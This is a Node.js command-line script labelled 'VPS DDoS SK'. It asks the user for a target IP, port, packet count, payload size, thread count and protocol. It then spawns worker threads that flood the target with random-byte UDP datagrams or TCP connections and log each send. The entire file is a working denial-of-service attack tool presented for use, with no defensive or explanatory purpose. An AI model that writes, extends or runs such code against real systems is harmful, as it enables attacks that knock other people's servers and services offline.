const dgram = require('dgram');
const net = require('net');
const crypto = require('crypto');
const { Worker, isMainThread, workerData } = require('worker_threads');
const readline = require('readline');

if (isMainThread) {
    const rl = readline.createInterface({
        input: process.stdin,
        output: process.stdout
    });

    console.log("\x1b[1;35m===================================================\x1b[0m");
    console.log("\x1b[1;31m                 VPS DDoS SK                      \x1b[0m");
    console.log("\x1b[1;35m===================================================\x1b[0m\n");

    rl.question("[?] Set Target VPS IP: ", (targetHost) => {
        if (!targetHost || targetHost.trim() === '') {
            console.log("\x1b[31m[-] Target cannot be empty.\x1b[0m");
            rl.close();
            process.exit(1);
        }

        rl.question("[?] Set Target Port [Default: 22]: ", (portInput) => {
            const targetPort = parseInt(portInput) || 22;

            console.log(`\x1b[33m[*] Pinging / Testing reachability to ${targetHost.trim()}:${targetPort}...\x1b[0m`);

            const socket = new net.Socket();
            socket.setTimeout(3000);
            let handled = false;

            socket.on('connect', () => {
                if (handled) return;
                handled = true;
                socket.destroy();
                console.log(`\x1b[32m[+] Target is reachable (Ping Success)!\x1b[0m\n`);
                promptAppSettings(rl, targetHost.trim(), targetPort);
            });

            socket.on('timeout', () => {
                if (handled) return;
                handled = true;
                socket.destroy();
                console.log(`\x1b[31m[-] Target Host Is Down (Timeout).\x1b[0m`);
                rl.close();
                process.exit(1);
            });

            socket.on('error', () => {
                if (handled) return;
                handled = true;
                socket.destroy();
                console.log(`\x1b[31m[-] Target Is Not Found.\x1b[0m`);
                rl.close();
                process.exit(1);
            });

            socket.connect(targetPort, targetHost.trim());
        });
    });

    function promptAppSettings(rl, targetHost, targetPort) {
        rl.question("[?] Set Total Packets/Connections (per Thread) [Default: 1000]: ", (packetsInput) => {
            const totalPackets = parseInt(packetsInput) || 1000;

            rl.question("[?] Set Payload Size / Weight (Bytes) [Default: 1024]: ", (sizeInput) => {
                const packetSize = parseInt(sizeInput) || 1024;

                rl.question("[?] Set Number of Threads (CPU Cores) [Default: 4]: ", (threadsInput) => {
                    const threadCount = parseInt(threadsInput) || 4;

                    rl.question("[?] Set Protocol (TCP / UDP) [Default: UDP]: ", (protocolInput) => {
                        const protocol = (protocolInput || 'UDP').trim().toUpperCase();
                        rl.close();

                        startAttack(targetHost, targetPort, totalPackets, packetSize, threadCount, protocol);
                    });
                });
            });
        });
    }

    function startAttack(targetHost, targetPort, totalPackets, packetSize, threadCount, protocol) {
        protocol = (protocol || 'UDP').trim().toUpperCase();
        console.log(`\n\x1b[1;31m[+] Deploying ${protocol} Pipeline Across ${threadCount} Cores Against ${targetHost}:${targetPort}...\x1b[0m\n`);

        for (let i = 0; i < threadCount; i++) {
            new Worker(__filename, {
                workerData: { 
                    protocol,
                    targetHost, 
                    targetPort, 
                    totalPackets, 
                    packetSize, 
                    coreId: i + 1 
                }
            });
        }
    }

} else {
    const { protocol, targetHost, targetPort, totalPackets, packetSize, coreId } = workerData;
    const payload = crypto.randomBytes(packetSize);
    let sentCount = 0;
    let failCount = 0;

    console.log(`\x1b[36m[CPU Core #${coreId}] Attack worker initialized (${protocol}) and ready.\x1b[0m`);

    if (protocol === 'TCP') {
        const MAX_CONCURRENT = 5;
        let activeConnections = 0;

        const sendTcp = () => {
            if (sentCount + failCount >= totalPackets) return;
            if (activeConnections >= MAX_CONCURRENT) return;

            activeConnections++;
            const client = new net.Socket();
            client.setTimeout(2000);

            client.connect(targetPort, targetHost, () => {
                client.write(payload, (err) => {
                    if (!err) {
                        sentCount++;
                        console.log(`\x1b[32m[Core #${coreId} - TCP]Sent Successfully -> ${targetHost}:${targetPort}\x1b[0m`);
                    } else {
                        failCount++;
                        console.log(`\x1b[31m[Core #${coreId} - TCP]Failed Send -> ${targetHost}:${targetPort}\x1b[0m`);
                    }
                    cleanup();
                });
            });

            client.on('timeout', () => {
                failCount++;
                console.log(`\x1b[31m[Core #${coreId} - TCP] Packet Failed (Timeout) -> ${targetHost}:${targetPort}\x1b[0m`);
                cleanup();
            });

            client.on('error', () => {
                failCount++;
                console.log(`\x1b[31m[Core #${coreId} - TCP] Packet Failed (Connection Error) -> ${targetHost}:${targetPort}\x1b[0m`);
                cleanup();
            });

            const cleanup = () => {
                activeConnections--;
                try { client.destroy(); } catch (e) {}
                checkDone();
                setImmediate(sendTcp);
            };
        };

        const checkDone = () => {
            if (sentCount + failCount >= totalPackets && activeConnections === 0) {
                console.log(`\n\x1b[32m[+] CPU Core #${coreId} (TCP): Finished! Sent: ${sentCount} | Failed: ${failCount}\x1b[0m`);
                process.exit(0);
            }
        };

        for (let i = 0; i < MAX_CONCURRENT; i++) {
            sendTcp();
        }

    } else {
        const clientSocket = dgram.createSocket('udp4');
        const MAX_UDP_CONCURRENT = 10;
        let activeUdp = 0;

        const sendUdp = () => {
            if (sentCount + failCount >= totalPackets) return;
            if (activeUdp >= MAX_UDP_CONCURRENT) return;

            activeUdp++;
            clientSocket.send(payload, 0, payload.length, targetPort, targetHost, (err) => {
                activeUdp--;
                if (!err) {
                    sentCount++;
                    console.log(`\x1b[32m[Core #${coreId} - UDP]Send Successfully -> ${targetHost}:${targetPort}\x1b[0m`);
                } else {
                    failCount++;
                    console.log(`\x1b[31m[Core #${coreId} - UDP] Packet Failed -> ${targetHost}:${targetPort}\x1b[0m`);
                }

                if (sentCount + failCount >= totalPackets && activeUdp === 0) {
                    try { clientSocket.close(); } catch (e) {}
                    console.log(`\n\x1b[32m[+] CPU Core #${coreId} (UDP): Finished! Sent: ${sentCount} | Failed: ${failCount}\x1b[0m`);
                    process.exit(0);
                    return;
                }

                setImmediate(sendUdp);
            });
        };

        for (let i = 0; i < MAX_UDP_CONCURRENT; i++) {
            sendUdp();
        }
    }
}